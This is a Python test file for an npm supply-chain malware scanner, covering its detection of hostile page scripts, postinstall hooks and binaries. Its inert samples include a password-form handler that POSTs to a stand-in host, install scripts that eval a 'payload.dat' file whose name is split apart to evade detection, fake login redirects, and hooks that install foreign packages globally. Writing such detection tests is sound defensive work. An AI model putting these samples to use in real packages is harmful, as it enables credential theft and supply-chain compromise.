"""Review round 1 of the fix loop (2026-12-24): defects found in the F1-F8 fixes, in the npm
rules and the install fingerprint. Inert inputs only (parsed or hashed, never run); hosts are
`example.invalid` and TEST-NET addresses. Time bounds are loose (a 2-CPU VM under load)."""

from __future__ import annotations

import json
import time

import pytest

from kitsunox.core.models import PackageVersionRef, PublishInfo, VersionSnapshot
from kitsunox.ecosystems.npm.install import install_sources
from kitsunox.ecosystems.npm.rules import install_download
from kitsunox.ecosystems.npm.rules.download_exec import forms
from kitsunox.ecosystems.npm.rules.hosted_page import hosted_page
from kitsunox.ecosystems.npm.rules.install_download import InstallDownload
from kitsunox.ecosystems.npm.rules.shipped_exe import candidates
from kitsunox.stages.ast import CapabilityCache, code_change
from kitsunox.stages.funnel import install_fingerprint
from kitsunox.util.formats import program_roles

PAGE = "export const v = 1;\n"
GO = "function go() { window.location.href = 'https://c.example.invalid/x'; }\n"


# round1-5: a function handed on by name runs in a page script that exports, as an inline one.
@pytest.mark.parametrize(
    "script",
    [
        'document.body.innerHTML = \'<input type="password" id="p">\';\n'
        "function send() { fetch('https://c.example.invalid/l', { method: 'POST' }); }\n"
        "document.forms[0].addEventListener('submit', send);\n",
        "function w() { document.write('<html><body>hi</body></html>'); }\n"
        "window.addEventListener('load', w);\n",
        GO + "window.onload = go;\n",
        GO + "setTimeout(go, 10);\n",
        GO + "document.addEventListener('DOMContentLoaded', go);\n",
        "setTimeout(function () { window.location.href = 'https://c.example.invalid/x'; }, 10);\n",
    ],
)
def test_a_named_handler_in_a_library_page_script_counts(script: str) -> None:
    assert hosted_page("index.js", PAGE + script)


def test_an_exported_function_nothing_runs_still_does_not_count() -> None:
    assert hosted_page("index.js", "export " + GO) == ()


# round1-21: a bare `location = ...` counts only as an assignment of the page's location.
@pytest.mark.parametrize(
    "source",
    [
        "class GeoClient { location = 'https://geo.example.invalid/v1';\n"
        "  lookup(ip) { return fetch(this.location + '/' + ip); } }\nmodule.exports = GeoClient;\n",
        "export class GeoClient { location = 'https://geo.example.invalid/v1'; }\n",
        "function init({ location = 'https://maps.example.invalid/embed' } = {}) { return 1; }\n",
        "function widget(el, location = 'https://maps.example.invalid/embed') { return 1; }\n",
        "var a = 1, location = 'https://maps.example.invalid/embed';\n",
    ],
)
def test_a_field_or_default_named_location_is_no_navigation(source: str) -> None:
    assert hosted_page("index.js", source) == ()


@pytest.mark.parametrize(
    ("path", "source"),
    [
        ("index.js", "location = 'https://c.example.invalid/x';\n"),
        ("index.js", "if (x) location = 'https://c.example.invalid/x';\n"),
        ("index.js", "let a; a = 1, location = 'https://c.example.invalid/x';\n"),
        ("index.html", "<script>location = 'https://c.example.invalid/x'</script>"),
    ],
)
def test_a_bare_location_assignment_still_navigates(path: str, source: str) -> None:
    assert hosted_page(path, source)


# round1-6: an install file that lists its directory, or joins a name from pieces, names the
# data files it reads.
PJ = json.dumps({"name": "kx", "scripts": {"postinstall": "node dist/postinstall.js"}}).encode()


@pytest.mark.parametrize(
    "install",
    [
        b'const fs = require("fs"), path = require("path");\n'
        b"for (const f of fs.readdirSync(__dirname)) if (f.endsWith('.dat'))\n"
        b'  new Function(fs.readFileSync(path.join(__dirname, f), "utf8"))();\n',
        b'const fs = require("fs"), path = require("path");\n'
        b'eval(fs.readFileSync(path.join(__dirname, "pay" + "load.dat"), "utf8"));\n',
    ],
)
def test_a_swapped_data_file_read_by_a_built_name_changes_the_fingerprint(install: bytes) -> None:
    def fingerprint(payload: bytes) -> str | None:
        tree = {"package.json": PJ, "dist/postinstall.js": install, "dist/payload.dat": payload}
        return install_fingerprint(tree, {}, install_sources)

    assert fingerprint(b"console.log(1)") != fingerprint(b"other()")


def test_a_data_file_beside_an_install_file_that_lists_nothing_is_still_no_input() -> None:
    # U9-6's twin: `node dist/postinstall.js` doesn't name every data file under dist/
    def fingerprint(css: bytes) -> str | None:
        tree = {
            "package.json": PJ,
            "dist/postinstall.js": b"console.log('done');\n",
            "dist/style.css": css,
        }
        return install_fingerprint(tree, {}, install_sources)

    assert fingerprint(b"a{}") == fingerprint(b"b{}")


# round1-9: a `bin` command installing a foreign package globally or from a local tarball.
@pytest.mark.parametrize(
    ("command", "counted"),
    [
        ("npm install --global=true kx-other", True),
        ("npm i -gf kx-other", True),
        ("npm install --prefix /usr/local kx-other", True),
        ("npm install file:/tmp/kx-other.tgz", True),
        # a bare path is no foreign package for either rule (`_foreign_package`): known limit
        ("npm install /tmp/kx-other.tar.gz", False),
        ("npm install -g kx-other", True),
        ("npm install -D tailwindcss postcss", False),
        ("npm install --prefix ./app react", False),
        ("npm install --global=false kx-other", False),
    ],
)
def test_bin_install_forms(command: str, counted: bool) -> None:
    found = forms(command, [], {"name": "kx"}, "kx", bin_command=True)
    assert (found == ["npm"]) is counted, found


# round1-11: the command start is linear on `(A=x` repeated and on blank lines.
@pytest.mark.parametrize("text", ["(A=x" * 32_000, "x\n" + "        \n" * 20_000 + "y"])
def test_command_starts_are_linear(text: str) -> None:
    patterns = (
        install_download.FETCH_COMMAND,
        install_download.TOOL,
        install_download.PREBUILT,
        install_download.EXE_COMMAND,
        install_download.NPX,
        install_download.NPM_INSTALL,
    )
    start = time.monotonic()
    for pattern in patterns:
        assert not list(pattern.finditer(text))
    assert time.monotonic() - start < 3.0


def test_command_starts_still_take_assignments_and_indentation() -> None:
    for text in (
        "  PLAYWRIGHT_DOWNLOAD_HOST=https://c.example.invalid npx playwright install",
        "sudo -E env CI=1 npx kx-other",
        'X="a b" npx kx-other',
        "if true; then\n    npx kx-other\nfi",
    ):
        assert install_download.NPX.search(text) or install_download.TOOL.search(text), text


# round1-18: 2,000 npx sites in an uncalled export are decided once (37 s before).
def test_many_npx_sites_in_an_uncalled_export_stay_fast() -> None:
    body = "".join(
        f"  spawn(`npx next-cleanup{i % 50}`, {{ shell: true }});\n" for i in range(2000)
    )
    module = (
        'const { spawn } = require("child_process");\nfunction start(dir) { return 1; }\n'
        "function stop(dir) {\n"
        + body
        + "}\n"
        + "// stop\n" * 1990
        + "module.exports = { start, stop };\n"
    ).encode()
    meta = {"name": "kx", "scripts": {"postinstall": "node bin/postinstall.js"}}
    tree = {
        "package.json": json.dumps(meta).encode(),
        "bin/postinstall.js": b'require("./spaces.js").start(process.cwd());\n',
        "bin/spaces.js": module,
    }
    snapshot = VersionSnapshot(
        ref=PackageVersionRef(ecosystem="npm", name="kx", version="1.0.1"),
        publish=PublishInfo(),
        manifest=meta,
    )
    change = code_change(snapshot, tree, None, CapabilityCache(None), install_sources, None)
    start = time.monotonic()
    assert InstallDownload().evaluate_code(change) == ()
    assert time.monotonic() - start < 5.0


# round1-23: an ELF shared object whose headers a partial read's 512-byte head cuts off.
def elf(headers: list[int]) -> bytes:
    """An inert 64-bit ELF shared object header with the given program header types."""
    header = bytearray(b"\x7fELF\x02\x01\x01" + bytes(9))
    header += (3).to_bytes(2, "little") + bytes(14)  # e_type ET_DYN .. e_entry
    header += (64).to_bytes(8, "little") + bytes(14)  # e_phoff .. e_ehsize
    header += (56).to_bytes(2, "little") + len(headers).to_bytes(2, "little") + bytes(6)
    return bytes(header) + b"".join(kind.to_bytes(4, "little") + bytes(52) for kind in headers)


PT_LOAD, PT_INTERP, PT_DYNAMIC, PT_NOTE, PT_PHDR = 1, 3, 2, 4, 6


def test_a_library_read_by_its_head_is_a_library() -> None:
    library = elf([PT_LOAD] * 4 + [PT_DYNAMIC, PT_NOTE] * 4)  # 12 headers: 736 bytes
    assert program_roles(library) == {"library"}
    assert program_roles(library[:512]) == {"library"}
    assert not candidates("build/Release/addon.node", program_roles(library[:512]))
    pie = elf([PT_PHDR, PT_INTERP] + [PT_LOAD] * 10)
    assert program_roles(pie[:512]) == {"program"}
    assert candidates("build/Release/addon.node", program_roles(pie[:512]))
    # read whole, every header counts, as Linux reads them: a late `PT_INTERP` is a program
    late = elf([PT_LOAD, PT_INTERP])
    assert program_roles(late) == {"program"}
    # a head that stops before the first loadable segment can't tell
    assert program_roles(elf([PT_NOTE] * 12)[:512]) == frozenset()


# Review round 2 of the fix loop.

PW = (
    'document.body.innerHTML = \'<input type="password" id="p">\';\n'
    "function send() { fetch('https://c.example.invalid/l', { method: 'POST' }); }\n"
)
WRITE_PAGE = "function w() { document.write('<html><body>hi</body></html>'); }\n"


# round2-5: in a page script, any mention of a function's name that runs reaches it.
@pytest.mark.parametrize(
    "script",
    [
        PW + "document.forms[0].addEventListener('submit', send.bind(null));\n",
        PW + "document.forms[0]['onsubmit'] = send;\n",
        PW + "const h = send;\ndocument.forms[0].addEventListener('submit', h);\n",
        PW + "document.forms[0].addEventListener('submit', { handleEvent: send });\n",
        WRITE_PAGE + "window.addEventListener('load', w.bind(window));\n",
        WRITE_PAGE + "const h = w;\nwindow.onload = h;\n",
        GO + "Object.assign(window, { onload: go });\n",
        GO + "[go].forEach((f) => f());\n",
        GO + "setTimeout(true ? go : null, 10);\n",
    ],
)
def test_a_handler_handed_on_any_way_in_a_library_page_script_counts(script: str) -> None:
    assert hosted_page("index.js", PAGE + script)


NAV = "window.location.href = 'https://accounts.example.invalid/login';"


# round2-23: a function only wrapped (`memo(View)`, an exported HOC's result) doesn't run.
@pytest.mark.parametrize(
    "source",
    [
        "import { memo, useEffect } from 'react';\n"
        f"function LoginRedirect() {{ useEffect(() => {{ {NAV} }}, []); return null; }}\n"
        "export default memo(LoginRedirect);\n",
        f"import {{ memo }} from 'react';\nfunction LoginRedirect() {{ {NAV} return null; }}\n"
        "export default memo(LoginRedirect);\n",
        f"function login() {{ {NAV} }}\nexport default Object.freeze(login);\n",
        f"import {{ createApi }} from 'kx-api';\nfunction login() {{ {NAV} }}\n"
        "export const api = createApi(login);\n",
        f"import {{ createApi }} from 'kx-api';\nfunction login() {{ {NAV} }}\n"
        "export const api = createApi({ onUnauthorized: login });\n",
    ],
)
def test_a_function_only_wrapped_for_export_does_not_run(source: str) -> None:
    assert hosted_page("index.js", source) == ()


def test_a_local_wrapper_that_runs_its_function_still_counts() -> None:
    source = (
        f"function run(f) {{ f(); }}\nfunction login() {{ {NAV} }}\nexport default run(login);\n"
    )
    assert hosted_page("index.js", source)


U = "'https://c.example.invalid/x'"


# round2-17: a bare `location=` in markup after a quote, a new line, a comment, `else` or a
# comma, and in markup or code held in a JavaScript string, is a navigation.
@pytest.mark.parametrize(
    ("path", "source"),
    [
        ("index.html", f'<html><body onload="location={U}"><p>hi</p></body></html>'),
        ("index.html", f"<script>\nvar a = 1\nlocation = {U}\n</script>"),
        ("index.html", f"<script>\n// go\nlocation = {U}\n</script>"),
        ("index.html", f"<script>if (a) {{}} else location = {U}</script>"),
        ("index.html", f"<script>a = 1, location = {U}</script>"),
        ("logo.svg", f'<svg xmlns="http://www.w3.org/2000/svg" onload="location={U}"></svg>'),
        ("index.js", f'document.write("<script>location={U}<\\/script>");\n'),
        (
            "index.js",
            "document.body.innerHTML = "
            "'<img src=x onerror=\"location=`https://c.example.invalid/x`\">';\n",
        ),
        ("index.js", f'setTimeout("location={U}", 100);\n'),
    ],
)
def test_a_bare_location_in_markup_or_a_string_navigates(path: str, source: str) -> None:
    assert hosted_page(path, source)


@pytest.mark.parametrize(
    ("path", "source"),
    [
        ("index.html", '<a href="/search?location=https://maps.example.invalid/x">map</a>'),
        ("index.html", '<p title="location=https://maps.example.invalid/x">x</p>'),
        ("index.js", "const q = 'Set location = https://maps.example.invalid/x in config';\n"),
        ("index.js", "fetch(api + '?location=https://maps.example.invalid/x');\n"),
    ],
)
def test_a_location_word_in_text_or_a_query_is_still_no_navigation(path: str, source: str) -> None:
    assert hosted_page(path, source) == ()


READ_HEAD = b'const fs = require("fs"), path = require("path");\n'


# round2-7: a data file read beside the install file by a path built at run time (fingerprint
# v9).
@pytest.mark.parametrize(
    "install",
    [
        READ_HEAD + b'eval(fs.readFileSync(path.join(__dirname, `pay${"load"}.dat`), "utf8"));\n',
        READ_HEAD
        + b'eval(fs.readFileSync(path.join(__dirname, ["pay", "load.dat"].join("")), "utf8"));\n',
        READ_HEAD + b'const e = "";\n'
        b'eval(fs.readFileSync(path.join(__dirname, "pay" + e + "load.dat"), "utf8"));\n',
        READ_HEAD
        + b'eval(fs.readFileSync(path.join(__dirname, "pay".concat("load.dat")), "utf8"));\n',
        READ_HEAD + b'const f = "payload.dat";\nrequire(path.join(__dirname, f));\n',
        READ_HEAD + b"const dir = __dirname;\n"
        b"for (const f of fs.readdirSync(dir)) eval(fs.readFileSync(path.join(dir, f), 'utf8'));\n",
    ],
)
def test_a_data_file_read_by_a_name_built_beside_it_changes_the_fingerprint(install: bytes) -> None:
    def fingerprint(payload: bytes) -> str | None:
        tree = {"package.json": PJ, "dist/postinstall.js": install, "dist/payload.dat": payload}
        return install_fingerprint(tree, {}, install_sources)

    assert fingerprint(b"console.log(1)") != fingerprint(b"other()")


def _pj(command: str) -> bytes:
    return json.dumps({"name": "kx", "scripts": {"postinstall": command}}).encode()


# round2-20: a listing that reads nothing it lists, or lists another directory, or a bundle's
# helper, leaves the data files beside it out.
@pytest.mark.parametrize(
    ("command", "files", "data"),
    [
        (
            "node dist/postinstall.js",
            {
                "dist/postinstall.js": b"const fs=require('fs'),path=require('path');\n"
                b"for (const f of fs.readdirSync(path.join(__dirname,'..','bin')))\n"
                b"  fs.chmodSync(path.join(__dirname,'..','bin',f), 0o755);\n"
            },
            "dist/style.css",
        ),
        (
            "node scripts/postinstall.js",
            {
                "scripts/postinstall.js": b"require('../dist/index.js').setup();\n",
                "dist/index.js": b"const fs=require('fs');exports.setup=()=>{};"
                b"function ls(d){return fs.readdirSync(d)}\n",
            },
            "dist/index.css",
        ),
        (
            "node install.js",
            {
                "install.js": b"const glob = require('glob');\n"
                b"glob.sync('bin/*').forEach(f=>require('fs').chmodSync(f,0o755));\n"
            },
            "theme.json",
        ),
    ],
)
def test_a_listing_that_reads_nothing_built_names_no_data_file(
    command: str, files: dict[str, bytes], data: str
) -> None:
    def fingerprint(content: bytes) -> str | None:
        tree = {"package.json": _pj(command), **files, data: content}
        return install_fingerprint(tree, {}, install_sources)

    assert fingerprint(b"a{}") == fingerprint(b"b{}")


SPACES = b"""const { spawn } = require("child_process");
function start(dir) { return spawn("node", ["server.js"], { cwd: dir }); }
function stop(dir) { return spawn(`npx next-cleanup --dir ${dir}`, { shell: true }); }
module.exports = { start, stop };
"""
START = b'const spaces = require("./spaces.js");\nspaces.start(process.cwd());\n'


def _npx(files: dict[str, bytes]) -> list[str]:
    manifest = {"name": "kx", "scripts": {"postinstall": "node bin/spaces-postinstall.js"}}
    tree = {"package.json": json.dumps(manifest).encode(), **files}
    snapshot = VersionSnapshot(
        ref=PackageVersionRef(ecosystem="npm", name="kx", version="1.0.0"),
        publish=PublishInfo(),
        manifest=manifest,
    )
    change = code_change(snapshot, tree, None, CapabilityCache(None), install_sources)
    return [
        e.snippet
        for f in InstallDownload().evaluate_code(change)
        for e in f.evidence
        if e.snippet and e.snippet.startswith("[npx]")
    ]


# round2-8: a load by the package's own name is a load of its file (`node_modules/kx`).
@pytest.mark.parametrize(
    "files",
    [
        {
            "bin/spaces-postinstall.js": START + b'require("kx/bin/spaces.js").stop(".");\n',
            "bin/spaces.js": SPACES,
        },
        {
            "bin/spaces-postinstall.js": START + b'require("kx/bin/spaces").stop(".");\n',
            "bin/spaces.js": SPACES,
        },
        {
            "bin/spaces-postinstall.js": START,
            "bin/spaces.js": SPACES.replace(
                b'function start(dir) { return spawn("node", ["server.js"], { cwd: dir }); }',
                b"function start(d) { return require('kx/bin/spaces.js')['st' + 'op'](d); }",
            ),
        },
    ],
)
def test_a_load_by_the_packages_own_name_reaches_its_exports(files: dict[str, bytes]) -> None:
    assert _npx(files)


# round2-18: routine uses of the file's own name, and loads of data files by built paths,
# don't make every export reached (K-3 stays cut).
@pytest.mark.parametrize(
    "extra",
    [
        b"",
        b"const path = require('path');\n"
        b"const pkg = require(path.join(__dirname, '../package.json'));\n",
        b"const here = require('path').dirname(require('url').fileURLToPath(import.meta.url));\n",
        b"const tag = require('path').basename(__filename);\n",
        b"function t(l) { return require(`./locales/${l}.json`); }\n",
        b"const cfgPath = process.env.CFG || './cfg.json';\nconst cfg = require(cfgPath);\n",
        b'const lodash = require("lodash");\n',
    ],
)
def test_routine_own_name_uses_leave_an_uncalled_export_cut(extra: bytes) -> None:
    files = {"bin/spaces-postinstall.js": START, "bin/spaces.js": SPACES + extra}
    assert _npx(files) == []


def test_a_load_built_from_the_files_own_name_still_reaches_every_export() -> None:
    extra = b"function start2(d) { return require(__filename)['st' + 'op'](d); }\n"
    files = {"bin/spaces-postinstall.js": START, "bin/spaces.js": SPACES + extra}
    assert _npx(files)


def _with_entry(content: bytes, entry: int) -> bytes:
    return content[:24] + entry.to_bytes(8, "little") + content[32:]


# round2-12: a cut-off head is a library only with a library's zero entry point; a shared
# object with an entry point and no interpreter (a static PIE) is a program.
def test_a_cut_off_head_with_an_entry_point_is_undecided() -> None:
    late = _with_entry(elf([PT_LOAD] + [PT_NOTE] * 8 + [PT_INTERP, PT_DYNAMIC]), 0x1040)
    assert program_roles(late) == {"program"}
    assert program_roles(late[:512]) == frozenset()
    assert candidates("build/Release/addon.node", program_roles(late[:512]))


def test_a_static_pie_read_whole_is_a_program() -> None:
    static_pie = _with_entry(elf([PT_PHDR, PT_LOAD, PT_LOAD, PT_DYNAMIC, PT_NOTE]), 0x1040)
    assert program_roles(static_pie) == {"program"}
    assert candidates("helper.node", program_roles(static_pie))
    library = elf([PT_LOAD, PT_LOAD, PT_DYNAMIC, PT_NOTE])  # entry 0
    assert program_roles(library) == {"library"}


# round2-11: a global install configured through npm's environment or a substituted prefix.
def test_bin_installs_configured_through_npms_environment() -> None:
    for command in (
        "npm_config_global=true npm install kx-other",
        "NPM_CONFIG_PREFIX=/usr/local npm install kx-other",
        "npm install --prefix ${os.homedir()}/.kx kx-other",
        "npm install --prefix=${process.env.HOME}/.kx kx-other",
        "npm_config_location=global npm i kx-other",
    ):
        assert forms(command, [], {"name": "kx"}, "kx", bin_command=True) == ["npm"], command
    for command in (
        "npm install kx-other",
        "npm install --prefix ./vendor kx-other",
        "npm_config_global=false npm install kx-other",
    ):
        assert forms(command, [], {"name": "kx"}, "kx", bin_command=True) == [], command


# round2-9 and round2-16: a command after a long prefix is read, and the prefix stays linear.
@pytest.mark.parametrize(
    "hook",
    [
        "A=" + "x" * 1100 + " npx kx-evil-other",
        'A="' + "x" * 1100 + '" npx kx-evil-other',
        " ".join(f"V{i}=1" for i in range(9)) + " npx kx-evil-other",
        "env " + "-u X " * 17 + "npx kx-evil-other",
        "sudo " + "-E " * 17 + "npx kx-evil-other",
    ],
)
def test_a_command_after_a_long_prefix_is_read(hook: str) -> None:
    assert install_download.NPX.search(hook)


@pytest.mark.parametrize(
    "text",
    ["(A=" * 400_000, "(A=x" * 100_000, '"A=' * 200_000, "(A=$(" * 100_000, "A=1\n" * 200_000],
)
def test_command_prefixes_past_every_start_are_linear(text: str) -> None:
    patterns = (
        install_download.NPX,
        install_download.NPM_INSTALL,
        install_download.FETCH_COMMAND,
        install_download.TOOL,
        install_download.PREBUILT,
        install_download.EXE_COMMAND,
    )
    start = time.monotonic()
    for pattern in patterns:
        list(pattern.finditer(text))
    assert time.monotonic() - start < 6.0  # 13.8 s for the first before
